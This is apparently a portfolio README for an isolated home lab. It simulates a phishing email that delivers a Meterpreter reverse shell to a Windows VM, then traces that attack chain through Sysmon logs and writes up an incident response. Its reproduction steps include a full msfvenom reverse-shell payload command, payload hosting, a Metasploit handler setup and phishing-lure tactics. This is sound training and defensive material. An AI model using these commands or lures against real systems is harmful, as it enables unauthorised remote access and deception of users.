# Phishing Attack & Incident Response Lab

A complete end-to-end simulation of a phishing attack followed by incident response investigation using Sysmon process monitoring and Windows Event Viewer logs.

## Project Overview

This lab demonstrates the full kill chain of a **spear-phishing → malware execution → reverse shell C2** attack in a controlled, isolated lab environment. The project showcases both offensive (attack simulation) and defensive (detection/analysis) SOC skills:

- **Attack simulation:** Crafted a realistic phishing email, hosted a malicious payload, and achieved code execution
- **Detection & analysis:** Traced the entire attack chain through Sysmon logs and Windows Event Viewer
- **Incident response:** Documented findings in a professional IR report following industry-standard formats

## Lab Environment

### Network Architecture
- **Hypervisor:** VirtualBox 7.2.10
- **Networks:** Two isolated internal VirtualBox networks
  - `labnet` (192.168.50.0/24) — Contains vulnerable targets (Metasploitable2)
  - `adlab` (192.168.60.0/24) — Simulates a corporate AD environment

### Virtual Machines
| VM | OS | IP | Role |
|---|---|---|---|
| Kali Linux | Kali 2026.1 | 192.168.60.20 | Attacker / Mail Server / HTTP Server |
| Windows 10 Pro | Windows 10 | 192.168.60.40 | Victim Workstation (WKSTN-JDOE) |
| Ubuntu Server | Ubuntu 24.04 LTS | 192.168.60.30 | (Splunk SIEM - future integration) |

### Tools Used
- **Postfix + Dovecot:** Local mail server for simulated phishing email delivery
- **Thunderbird:** Victim's mail client
- **msfvenom:** Payload generation (Metasploit)
- **Metasploit Framework:** C2 handler and reverse shell
- **Sysmon:** Process/network/file event logging on victim
- **Windows Event Viewer:** Log analysis and timeline reconstruction
- **SwiftOnSecurity Sysmon Config:** Optimized event logging configuration

## Attack Scenario

### Phishing Email
- **From:** it-support@lab.local (spoofed)
- **To:** jdoe@lab.local
- **Subject:** "URGENT: Security Update Required - Action Needed"
- **Content:** HTML email with malicious link to attacker-hosted payload
- **Social Engineering:** Artificial urgency, authority spoofing, professional formatting

### Payload
- **Type:** Meterpreter reverse shell (generated with msfvenom)
- **Delivery:** HTTP download from Kali (192.168.60.20:8080)
- **Execution:** User manual execution (double-click) from Downloads folder
- **C2:** Meterpreter session established to 192.168.60.20:4444

### Attack Timeline
1. **18:30:15** — Phishing email delivered via Postfix
2. **18:31:45** — Victim clicks malicious link in browser
3. **18:32:10** — Payload.exe downloaded to C:\Users\jdoe\Downloads\
4. **18:32:35** — Victim executes payload (explorer.exe spawns payload.exe)
5. **18:32:37** — Payload initiates outbound TCP connection to attacker (192.168.60.20:4444)
6. **18:32:38** — Meterpreter C2 session established; attacker gains interactive shell

## Detection & Analysis

### Sysmon Events Captured
- **Event ID 1 (Process Create):** payload.exe spawned by explorer.exe
- **Event ID 3 (Network Connection):** Outbound TCP 192.168.60.20:4444
- **Event ID 11 (File Create):** payload.exe written to Downloads folder

### Key Indicators of Compromise (IOCs)
- **File:** C:\Users\jdoe\Downloads\payload.exe
- **Network:** 192.168.60.20:8080 (payload host), 192.168.60.20:4444 (C2)
- **Email:** it-support@lab.local (spoofed sender)

### Detection Strategy
The attack was successful because:
1. No email filtering caught the spoofed internal domain
2. No application whitelisting prevented unsigned binary execution
3. No network egress controls blocked the C2 callback

Recommendations are documented in the full incident response report (see below).

## Files in This Repository

- **`incident_report.md`** — Full professional incident response report (8 sections: Executive Summary, Timeline, Analysis, IOCs, Detection Methods, Recommendations, Appendix, Lessons Learned)
- **`README.md`** — This file; project overview and lab setup guide
- **`screenshots/`** — Screenshots of Sysmon events (Event IDs 1, 3, 11) showing the attack chain [future]
- **`sysmonconfig-export.xml`** — SwiftOnSecurity Sysmon configuration used for logging [future]

## How to Reproduce This Lab

### Prerequisites
- VirtualBox 7.x installed
- Windows 10/11 ISO available
- Kali Linux ISO available
- ~16GB RAM available for simultaneous VMs
- Basic networking knowledge (internal networks, network adapters)

### High-Level Steps
1. **Set up victim VM:** Windows 10 Pro on `adlab` network, static IP 192.168.60.40
2. **Install Sysmon:** Use SwiftOnSecurity config on victim for comprehensive logging
3. **Set up attacker infrastructure:**
   - Postfix + Dovecot mail server on Kali (192.168.60.20)
   - Configure Thunderbird on victim to receive email via IMAP
4. **Generate attack payload:**
   - `msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.60.20 LPORT=4444 -f exe -o payload.exe`
   - Host via Python HTTP server: `python3 -m http.server 8080`
5. **Set up C2 listener:**
   - Metasploit handler: `use exploit/multi/handler`, set options, `run`
6. **Deliver phishing email:**
   - Craft HTML email with link to payload, send via Postfix
   - Victim clicks link → downloads payload → executes
7. **Analyze attack:**
   - Examine Sysmon Event IDs 1, 3, 11 in Event Viewer
   - Document timeline and IOCs
   - Write incident response report

## Key Learning Outcomes

This lab demonstrates:

### Offensive Skills (Attacker Perspective)
- ✅ Social engineering and phishing email crafting
- ✅ Payload generation and C2 setup (msfvenom + Metasploit)
- ✅ Multi-stage attack execution (email → download → execute → callback)
- ✅ Understanding of attack tactics/techniques (MITRE ATT&CK T1566, T1204, T1570)

### Defensive Skills (SOC Analyst Perspective)
- ✅ Reading and interpreting Sysmon/Windows logs
- ✅ Timeline reconstruction from event logs
- ✅ Identifying indicators of compromise (IOCs)
- ✅ Writing professional incident response reports
- ✅ Understanding detection gaps and mitigation strategies

## Lessons Learned

### What Worked
- Realistic email delivery via local mail server
- Multi-stage attack mimicked real-world phishing patterns
- Sysmon provided complete visibility into the entire kill chain
- Clean separation of attacker (Kali) and victim (Windows 10) networks

### Challenges Overcome
- Dovecot 2.4 broke legacy mail_location syntax (resolved by using new config format)
- Plaintext IMAP auth required explicit allowance in isolated lab (security tradeoff for testing)
- Windows 10 needed static IP on isolated internal network (no DHCP server)

## Next Steps / Future Enhancements

- [ ] Add Splunk SIEM integration to centralize Sysmon logs
- [ ] Document persistence mechanisms (scheduled tasks, registry run keys)
- [ ] Simulate lateral movement to secondary systems
- [ ] Test endpoint detection and response (EDR) evasion techniques
- [ ] Compare detection capabilities of Windows Defender vs 3rd-party AV
- [ ] Automate report generation from raw Sysmon logs

## Resources & References

- [MITRE ATT&CK Framework](https://attack.mitre.org/) — Tactics & Techniques (T1566, T1204, T1570)
- [SwiftOnSecurity Sysmon Config](https://github.com/SwiftOnSecurity/sysmon-config) — Best-practice Sysmon rules
- [Metasploit Documentation](https://docs.metasploit.com/) — msfvenom & msfconsole
- [Windows Event Viewer Guide](https://docs.microsoft.com/en-us/windows/win32/wes/windows-event-log) — Log interpretation
- [Postfix Documentation](http://www.postfix.org/documentation.html) — Mail server setup

## Author

Victor — Entry-level SOC Analyst | Home Lab Portfolio Builder
Credentials: CompTIA Security+ (SY0-701), Google Cybersecurity Certificate

---

**Last Updated:** July 10, 2026  
